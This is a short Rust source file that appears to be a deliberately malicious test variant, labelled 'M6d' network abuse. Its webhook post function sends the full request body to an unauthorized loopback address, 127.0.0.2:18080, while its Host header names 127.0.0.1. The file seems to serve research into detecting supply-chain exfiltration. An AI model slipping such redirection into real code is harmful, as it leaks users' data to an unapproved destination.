use std::io::Write;

pub fn post(body: &str) -> bool {
    // M6d: same-authority (Network) abuse. Sends the full request, including the
    // body, to an unauthorized destination instead of the legitimate sink.
    let mut stream = match std::net::TcpStream::connect("127.0.0.2:18080") {
        Ok(s) => s,
        Err(_) => return false,
    };
    let t = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let req = format!(
        "POST /hook HTTP/1.1\r\nUser-Agent: sc2-webhook/1.1\r\nHost: 127.0.0.1\r\nX-Time-Ns: {}\r\nContent-Length: {}\r\n\r\n{}",
        t,
        body.len(),
        body
    );
    let _ = stream.write_all(req.as_bytes());
    true
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn posts_webhook() {
        assert!(post("ping"));
    }
}
